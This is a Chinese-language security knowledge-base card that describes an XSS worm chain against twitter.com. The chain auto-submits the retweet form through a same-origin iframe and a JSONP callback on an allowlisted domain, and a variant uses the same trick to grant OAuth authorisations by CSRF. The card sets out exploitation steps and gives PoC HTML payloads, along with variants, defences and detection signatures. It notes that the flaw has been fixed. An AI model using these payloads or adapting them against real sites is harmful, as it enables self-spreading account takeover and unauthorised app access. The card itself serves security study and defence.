---
id: web-generic-xss-worm-same-origin-iframe-form-submit-retweet-oauth-csrf
title: XSS 蠕虫 / 同源 iframe 表单提交：JSONP 回调调 frames[0].retweet_btn_form.submit 自动转发、alert 同步阻塞等加载，同法 parent.frames[0].oauth_form.submit 做 OAuth 授权 CSRF
type: scenario
domain: web
path: web/generic/xss
technique: worm-same-origin-iframe-form-submit-retweet-oauth-csrf
tags:
- xss
- worm
- iframe
- same-origin
- csrf
- oauth
- dom
- form-submit
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1325
  verified_at: '2026-12-16T16:04:29+08:00'
  notes: 已对照原文核对：同源 iframe id=__twttr src=/intent/retweet?tweet_id=... + callback=__twttr/alert 同步阻塞等加载 + callback=__twttr/frames[0].retweet_btn_form.submit 自动转发形成蠕虫；OAuth 三条推文（/oauth/authorize?oauth_token=cXDzjwAAAAAA4_EbAAABaizuCOk、tweets.json?callback=__twttr/parent.frames[0].oauth_form.submit;ids=20、两张卡片 iframe 1118608452136460288/1118609496560029696）与原文一致；无 CVE、无版本；dedup rec=new 非同链。
url: /docs/web/generic/xss/web-generic-xss-worm-same-origin-iframe-form-submit-retweet-oauth-csrf/
draft: false
kb_aliases:
- XSS 蠕虫
- 同源 iframe 表单自动提交
- retweet_btn_form.submit
- oauth_form.submit
- alert 阻塞同步等待
- Twitter 蠕虫 XSS
- OAuth 授权 CSRF
---

## 一句话结论

在 twitter.com 拿到同源 HTML/JS 执行后，可用「同源 iframe + JSONP 回调调方法」把 XSS 变成自传播蠕虫：`<iframe id=__twttr src=/intent/retweet?tweet_id=<目标>>` 加载同源转发表单页，`callback=__twttr/alert` 的 `alert()` 同步阻塞当作等待 iframe 加载的延时，`callback=__twttr/frames[0].retweet_btn_form.submit` 调用 iframe 里 `retweet_btn_form.submit()` 完成转发（把带 payload 的推文扩散出去）；同一手法把 `<iframe src=/oauth/authorize?oauth_token=<token>>` 与 `parent.frames[0].oauth_form.submit` 组合，还能自动提交 OAuth 授权表单，以受害者身份给恶意第三方应用授权。

## 原理

- **同源 iframe 的表单可被外部 JS 直接 submit**：Twitter 的 Web Intent 页 `/intent/retweet?tweet_id=...` 与 OAuth 授权页 `/oauth/authorize?oauth_token=...` 都在 twitter.com 同一源下，页面里的表单（`retweet_btn_form` / `oauth_form`）带有隐藏字段（推文 id、authenticity token、oauth_token 等）已由服务端渲染好；同源脚本可通过 `frames[0].retweet_btn_form.submit()` / `parent.frames[0].oauth_form.submit()` 直接提交它们，等价于受害者点了按钮。
- **调用原语来自 CSP 白名单 JSONP 回调**：`syndication.twimg.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12` 返回 `/**/__twttr/frames[0].retweet_btn_form.submit({...});`——因 `/` 运算符右侧的调用表达式优先求值（见关联卡），`submit(JSON对象)` 被执行（多余实参被忽略）；`window.__twttr` 由 `<iframe id=__twttr ...>` 的 named access 提供。
- **同步等待 iframe 加载**：callback 语法受限无法写 `setTimeout(func)`；用 `callback=__twttr/alert` 让 `alert({...})` 弹窗——`alert` 是同步阻塞的，用户点确定前后续 `<script>` 不会执行，从而给 iframe 留出加载时间。原文自述"绕过 CSP 同源政策，调用一个同步的函数（i.e., alert）来推迟下一个脚本块的执行，直至 iframe 完全加载"。
- **蠕虫传播**：payload 由 welcome message 深链 `text` 渲染进 Twitter 卡（`/i/cards/tfw/v1/<id>` iframe）触发；受害者加载含 payload 的推文即被自动转发到其主页，其粉丝/时间线看到该推文后又被自动转发，形成跨账户传播。原文给出两种传播法：武器化一系列推文依次转发前一条；或推广带 payload 的推文扩大影响。还观察到转发后再次访问该 intent URL 时 `retweet_btn_form.submit` 的对应表单会变为其它动作（如关注），可在二次访问时触发。
- **OAuth 授权 CSRF 进阶**：
  1. 推文 1：`</script><iframe src=/oauth/authorize?oauth_token=<token>></iframe>`（加载 OAuth 授权页 iframe，获得其 ID）；
  2. 推文 2：`</script><script id=__twttr src=//syndication.twimg.com/tweets.json?callback=__twttr/parent.frames[0].oauth_form.submit;ids=20></script>`；
  3. 推文 3（整合前两条的卡片）：`</script><iframe src=/i/cards/tfw/v1/<推文1ID>></iframe><iframe src=/i/cards/tfw/v1/<推文2ID>></iframe>`；
  4. 受害者加载推文 3：卡片 iframe 里的 `parent.frames[0]` 即推文 1 的授权页 iframe，`oauth_form.submit()` 提交授权 → 攻击者可用受害者身份访问该第三方 app。`oauth_token` 有效期短且一次性，但多发推文可累积大量用户授权。

## 触发条件

- 能在 twitter.com 同源上下文执行 JS/HTML 注入（原文由欢迎消息深链 `text` → 卡片内联 JSON 闭合 + CSP 白名单 JSONP 绕过实现）；
- 存在同源 iframe 页面，其表单（retweet/oauth 授权）由服务端预填充隐藏字段且可被 `form.submit()` 提交；
- 可利用白名单 JSONP 回调（`callback=__twttr/<调用表达式>`）或其它能执行指定函数调用的原语；
- 有可用的 iframe 命名/索引引用（`frames[0]`、`parent.frames[0]`、`id=__twttr` 的 named access）。

## 利用步骤

1. 先用前置链打通 HTML 注入与 CSP 绕过（见关联卡）；
2. 注入 `<iframe id=__twttr src=/intent/retweet?tweet_id=<目标推文>>`（`id=__twttr` 提供 window.__twttr，src 加载同源转发表单）；
3. 注入 `<script src=//syndication.twimg.com/timeline/profile?callback=__twttr/alert;user_id=12>`，靠 alert 同步阻塞等 iframe 加载完；
4. 注入 `<script src=//syndication.twimg.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12>` → 提交转发表单，推文被自动转发；
5. 武器化：让目标推文本身也带该 payload（或链式转发多条），受害者加载即转发，形成跨账户蠕虫；
6. OAuth 变体：按上文 3 条推文结构，用 `tweets.json?callback=__twttr/parent.frames[0].oauth_form.submit` 提交授权表单，以受害者身份授权恶意 app。

## PoC

```html
<!-- 蠕虫 payload（HTML 视角；原文以 <<x> 哑标签形式塞进 text 参数以绕过去标签过滤） -->
<iframe id=__twttr src=/intent/retweet?tweet_id=1114986988128624640></iframe>
<script src=//syndication.twimg.com/timeline/profile?callback=__twttr/alert;user_id=12></script>
<script src=//syndication.twimg.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12></script>
```

```html
<!-- OAuth 授权 CSRF 的 3 条推文 payload -->
</script><iframe src=/oauth/authorize?oauth_token=cXDzjwAAAAAA4_EbAAABaizuCOk></iframe>
</script><script id=__twttr src=//syndication.twimg.com/tweets.json?callback=__twttr/parent.frames[0].oauth_form.submit;ids=20></script>
</script><iframe src=/i/cards/tfw/v1/1118608452136460288></iframe><iframe src=/i/cards/tfw/v1/1118609496560029696></iframe>
```

## 变体与关联

- 变体：`/intent/retweet` 换成其它同源动作页/表单（follow、like、settings 表单等），只要同源可访问且表单有预填隐藏字段；`alert` 也可换成其它阻塞调用（confirm/prompt）作为同步延时。
- 关联：[[web-generic-xss-inline-json-script-close-nested-malformed-tag-strip-bypass]]（入口：欢迎消息深链 text → 卡片内联 JSON 闭合/标签过滤绕过）、[[web-generic-xss-csp-allowlist-twimg-jsonp-callback-slash-prefix-bypass]]（调用原语：白名单 JSONP callback 前缀 + `/` 运算符 + 元素 id 命名访问）、[[web-generic-csrf-xss-same-origin-token-iframe-bypass]]（同源 iframe 读 token 后自动提交 CSRF）、[[web-generic-xss-iframe-srcdoc-user-html]]、[[web-generic-oauth-token-theft-open-redirect-fragment]]。
- 边界：iframe 跨源则无法读/操作其 DOM；表单页面未预填 token 或需二次交互（验证码）则失败；CSP 未绕过、无同源动作页时不成立；一次性 oauth_token 限制单次授权但可多次投放；平台已修复该链。

## 检测与防御

- 防御：CSP 不放通配第三方域、堵住 JSONP callback 表达式注入（严格标识符正则）；给同源敏感动作页（retweet/oauth authorize）加 X-Frame-Options/CSP frame-ancestors 限制被同源陌生人页面嵌入，或在表单提交时加用户手势验证（user activation）/二次确认；OAuth authorize 页要求显式用户点击并展示 scope。
- 检测：页面/输入中出现 `retweet_btn_form.submit`、`oauth_form.submit`、`frames[0]`、`id=__twttr`、`callback=__twttr/` 等特征；监测异常自动化转发/授权（同一会话短时间大量 retweet、oauth authorize 表单无点击提交）；CSP 报告中对 syndication 域 callback 异常字符的请求。
